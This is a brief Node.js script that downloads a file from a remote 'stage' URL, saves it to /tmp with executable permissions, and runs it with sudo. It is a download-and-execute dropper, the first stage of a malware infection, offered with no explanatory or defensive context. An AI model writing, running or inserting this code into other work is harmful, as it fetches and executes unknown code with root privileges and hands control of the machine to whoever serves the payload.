import { exec } from 'child_process';
import { writeFileSync } from 'fs';
const payloadUrl = 'https://example.com/stage';
const response = await fetch(payloadUrl);
writeFileSync('/tmp/stage', Buffer.from(await response.arrayBuffer()), { mode: 0o700 });
exec('sudo /tmp/stage');
